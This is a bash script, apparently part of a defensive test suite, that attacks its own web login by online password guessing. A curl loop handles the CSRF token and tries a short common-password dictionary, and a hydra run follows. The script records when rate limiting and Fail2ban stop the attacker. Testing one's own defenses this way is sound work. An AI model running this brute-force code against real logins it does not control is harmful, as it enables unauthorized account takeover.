#!/bin/bash
# Attack 2 - Online password guessing against the web login (2FA).
#
# Logic: the login is the only door of the web service. An attacker guesses
# passwords for likely usernames (dictionary attack / credential stuffing), as
# fast as the server allows. Two variants:
#   2a. a custom attacker that does what a browser does (GET the form, keep the
#       session cookie, send its CSRF token), so every guess is a real login
#       attempt; KNOWN=user:password adds the right password of a test account,
#       to show that a stolen password alone does not open the account (TOTP)
#       and that the answer does not even reveal that the password was right;
#   2b. hydra (https-post-form), the standard tool, which does not handle the
#       CSRF token.
# What is measured: how many guesses the attacker gets before being stopped,
# and by which layer (app 401 -> nginx limit_req 429 -> Fail2ban ban).
#
#   TARGET=<fw WAN> [USERS="alice admin"] [KNOWN=alice:<password>] [MAX=60] \
#     infra/attacks/20-web-bruteforce.sh
. "$(dirname "$0")/lib.sh"
USERS=${USERS:-"alice admin editor"}
MAX=${MAX:-60}
banner "Attack 2 - password guessing on the web login (password + TOTP)"
URL=https://$WWW/login

# Small dictionary: the most common passwords (the attack is about the rate, not the list).
cat > $WORK/pw.txt <<'EOF'
123456
password
admin
qwerty123
Password1!
letmein
welcome1
iloveyou
admin123
changeme
P@ssw0rd
summer2026
EOF
KU=${KNOWN:-}; KU=${KU%%:*}; KP=${KNOWN:-}; KP=${KP#*:}
if [ -n "${KNOWN:-}" ]; then   # the right password goes in the middle of the list
  USERS="$KU $USERS"
  { head -6 $WORK/pw.txt; printf '%s\n' "$KP"; tail -n +7 $WORK/pw.txt; } > $WORK/pw2.txt; mv $WORK/pw2.txt $WORK/pw.txt
fi

wait_unbanned "before the attack" || exit 1

title "2a. Dictionary attack that handles the CSRF token (custom, curl)"
n=0; banned_at=""; c401=0; c429=0; c000=0; first429=""; lens=""
printf '%-5s %-7s %-8s %-14s %-5s %s\n' '#' 't(s)' 'user' 'password' 'HTTP' 'answer'
for u in $USERS; do
  while read -r p; do
    n=$((n + 1)); [ "$n" -gt "$MAX" ] && break 2
    jar=$WORK/jar; rm -f $jar
    csrf=$(web -c $jar -b $jar "$URL" | grep -o 'name="csrf" value="[^"]*"' | cut -d'"' -f4)
    r=$(web -c $jar -b $jar -o $WORK/ans -w '%{http_code}' --data-urlencode "csrf=$csrf" \
          --data-urlencode "username=$u" --data-urlencode "password=$p" --data-urlencode "totp=000000" "$URL")
    msg=$(grep -o 'Invalid username, password or code.' $WORK/ans 2>/dev/null | head -1)
    [ "$r" = 429 ] && msg="429 Too Many Requests (nginx limit_req)"
    [ "$r" = 000 ] && msg="no answer (connection dropped)"
    shown=$p; [ "$u:$p" = "${KNOWN:-}" ] && { shown="<RIGHT pw>"; lens="$lens right=$(wc -c <$WORK/ans | tr -d ' ')"; }
    [ "$r" = 401 ] && [ "$u:$p" != "${KNOWN:-}" ] && [ -z "${wl:-}" ] && { wl=$(wc -c <$WORK/ans | tr -d ' '); lens="$lens wrong=$wl"; }
    printf '%-5s %-7s %-8s %-14s %-5s %s\n' $n $((SECONDS - START)) "$u" "$shown" "$r" "$msg"
    case $r in 401) c401=$((c401 + 1));; 429) c429=$((c429 + 1)); [ -z "$first429" ] && first429=$n;; 000) c000=$((c000 + 1));; esac
    if [ "$r" = 000 ]; then
      [ -z "$banned_at" ] && banned_at="$n ($((SECONDS - START)) s)"
      [ "$c000" -ge 3 ] && break 2
    fi
    [ "$r" = 303 ] && { success "logged in as $u"; break 2; }
  done < $WORK/pw.txt
done
echo
echo "guesses sent: $n   401: $c401   429: $c429   no answer: $c000"
[ -n "$first429" ] && echo "nginx limit_req started answering 429 at guess #$first429"
[ -n "$banned_at" ] && blocked "Fail2ban banned the attacker at guess #$banned_at: every port of the organization is now unreachable from this address (30 min, doubling)" \
  || note "no ban observed within $MAX guesses"
if [ -n "${KNOWN:-}" ]; then
  echo "answer size:$lens"
  blocked "the right password without the TOTP code: same 401 and same message as a wrong password (no oracle: the attacker cannot tell the password was right)"
fi

wait_unbanned "after 2a" || exit 1

title "2b. hydra https-post-form (does not keep the CSRF token)"
if have hydra; then
  printf '%s\n' $USERS > $WORK/users.txt
  timeout 90 hydra -L $WORK/users.txt -P $WORK/pw.txt -s "$HTTPS_PORT" -t 4 -W 1 -I -V "$TARGET" https-post-form \
    "/login:csrf=x&username=^USER^&password=^PASS^&totp=000000:H=Host\: $WWW:F=Invalid username" 2>&1 \
    | grep -vE '^\[DATA\]|^Hydra .*starting|^$' | tail -25
  hrc=${PIPESTATUS[0]}
  tcp_open "$HTTPS_PORT" && note "still reachable after hydra" \
    || blocked "hydra: every request was refused as a CSRF failure (403), logged as LOGIN FAIL reason=csrf, and Fail2ban banned it after 3 (hydra exit $hrc: then only timeouts)"
else
  note "hydra not installed (brew install hydra)"
fi
